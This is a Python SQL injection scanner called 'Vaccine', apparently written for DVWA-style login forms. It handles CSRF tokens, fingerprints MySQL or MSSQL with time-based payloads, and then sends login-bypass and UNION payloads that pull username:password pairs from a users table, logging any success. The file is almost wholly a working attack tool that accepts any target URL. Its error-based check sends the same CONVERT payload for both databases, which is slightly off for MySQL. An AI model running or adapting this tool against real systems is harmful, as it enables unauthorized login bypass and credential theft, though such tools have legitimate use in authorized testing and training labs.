#!/usr/bin/env python3
import argparse
import requests
import json
import time
import re
from urllib.parse import urlparse

def colorize(text, color):
    colors = {
        'red': '\033[91m',
        'green': '\033[92m',
        'yellow': '\033[93m',
        'blue': '\033[94m',
        'reset': '\033[0m'
    }
    return f"{colors.get(color, '')}{text}{colors['reset']}"

class Vaccine:
    def __init__(self, target, method='POST', archive='archive.json'):
        self.target = target
        self.method = method.upper()
        self.archive_file = archive
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Vaccine SQLi Scanner/1.0',
            'Accept': '*/*',
            'Connection': 'keep-alive',
            'Referer': target
        })
        self.supported_dbs = ['mysql', 'mssql']
        self.db_type = None
        self.archive = {
            'targets': {},
            'payloads': [],
            'findings': []
        }

    def load_archive(self):
        try:
            with open(self.archive_file, 'r') as f:
                self.archive = json.load(f)
        except (FileNotFoundError, json.JSONDecodeError):
            self.archive = {
                'targets': {},
                'payloads': [],
                'findings': []
            }

    def save_archive(self):
        with open(self.archive_file, 'w') as f:
            json.dump(self.archive, f, indent=2)

    def get_csrf_token(self):
        try:
            response = self.session.get(self.target)
            token_match = re.search(
                r"name=['\"]user_token['\"].*?value=['\"](.+?)['\"]", 
                response.text,
                re.IGNORECASE
            )
            return token_match.group(1) if token_match else None
        except Exception as e:
            print(colorize(f"[-] CSRF token error: {e}", 'red'))
            return None

    def detect_db_type(self):
        """Enhanced DVWA-specific database detection"""
        # First try MySQL-specific probing
        mysql_payload = "' AND SLEEP(5)-- "
        start_time = time.time()
        try:
            test_data = {
                'username': mysql_payload,
                'password': 'test',
                'Login': 'Login',
                'user_token': self.get_csrf_token()
            }
            response = self.session.post(self.target, data=test_data, timeout=10)
            if time.time() - start_time > 5:  # Time-based detection
                self.db_type = 'mysql'
                print(colorize("[*] Detected database: MySQL (time-based)", 'yellow'))
                return True
        except requests.exceptions.Timeout:
            self.db_type = 'mysql'
            print(colorize("[*] Detected database: MySQL (time-based)", 'yellow'))
            return True
        except Exception:
            pass

        # Then try MSSQL-specific probing
        mssql_payload = "' WAITFOR DELAY '0:0:5'--"
        start_time = time.time()
        try:
            test_data = {
                'username': mssql_payload,
                'password': 'test',
                'Login': 'Login',
                'user_token': self.get_csrf_token()
            }
            response = self.session.post(self.target, data=test_data, timeout=10)
            if time.time() - start_time > 5:  # Time-based detection
                self.db_type = 'mssql'
                print(colorize("[*] Detected database: MSSQL (time-based)", 'yellow'))
                return True
        except requests.exceptions.Timeout:
            self.db_type = 'mssql'
            print(colorize("[*] Detected database: MSSQL (time-based)", 'yellow'))
            return True
        except Exception:
            pass

        # Fallback to error-based detection
        error_payloads = {
            'mysql': "' AND 1=CONVERT(INT,@@version)--",
            'mssql': "' AND 1=CONVERT(INT,@@VERSION)--"
        }

        for db_type, payload in error_payloads.items():
            try:
                test_data = {
                    'username': payload,
                    'password': 'test',
                    'Login': 'Login',
                    'user_token': self.get_csrf_token()
                }
                response = self.session.post(self.target, data=test_data)
                
                if ("conversion" in response.text.lower() or 
                    "syntax" in response.text.lower() or
                    "sql" in response.text.lower()):
                    self.db_type = db_type
                    print(colorize(f"[*] Detected database: {db_type.upper()} (error-based)", 'yellow'))
                    return True
            except Exception:
                continue
        
        print(colorize("[-] Database type not supported (only MySQL/MSSQL supported)", 'red'))
        return False

    def is_login_bypassed(self, response):
        return (
            response.status_code == 302 or 
            'index.php' in response.url or
            'security.php' in response.url
        )

    def test_injection(self, injection_point, params):
        if not self.detect_db_type():
            return False

        payloads = {
            'mysql': [
                {"payload": "' OR 1=1#", "type": "boolean_based"},
                {"payload": "admin'--", "type": "comment_based"},
                {"payload": "' UNION SELECT null,concat(username,':',password) FROM users#", "type": "union_based"}
            ],
            'mssql': [
                {"payload": "' OR 1=1--", "type": "boolean_based"},
                {"payload": "admin'--", "type": "comment_based"},
                {"payload": "' UNION SELECT null,username+':'+password FROM users--", "type": "union_based"}
            ]
        }.get(self.db_type, [])

        for payload in payloads:
            try:
                test_data = params.copy()
                test_data[injection_point] = payload['payload']
                test_data['user_token'] = self.get_csrf_token()
                
                response = self.session.post(
                    self.target,
                    data=test_data,
                    allow_redirects=True
                )

                self.archive['payloads'].append({
                    'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
                    'payload': payload['payload'],
                    'db_type': self.db_type,
                    'response_code': response.status_code,
                    'redirected_to': response.url
                })

                if self.is_login_bypassed(response):
                    self.archive['findings'].append({
                        'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
                        'type': 'login_bypass',
                        'db_type': self.db_type,
                        'payload': payload['payload'],
                        'redirect_url': response.url,
                        'evidence': 'Successful redirect to protected page'
                    })
                    print(colorize(f"[+] Success with {self.db_type.upper()} payload: {payload['payload']}", 'green'))
                    return True

            except Exception as e:
                print(colorize(f"[-] Test failed: {e}", 'red'))
        
        return False

    def scan(self):
        self.load_archive()
        form_data = {
            'username': '',
            'password': '',
            'Login': 'Login',
            'user_token': self.get_csrf_token()
        }

        print(colorize("[*] Testing username field", 'blue'))
        if self.test_injection('username', form_data):
            print(colorize("[+] Vulnerability confirmed!", 'green'))
        
        self.save_archive()

def main():
    parser = argparse.ArgumentParser(description='Vaccine - SQLi Scanner (MySQL/MSSQL only)')
    parser.add_argument('target', help='Target URL')
    parser.add_argument('-o', '--output', default='archive.json', help='Output file')
    
    args = parser.parse_args()
    
    scanner = Vaccine(args.target, method='POST', archive=args.output)
    scanner.scan()

if __name__ == '__main__':
    main()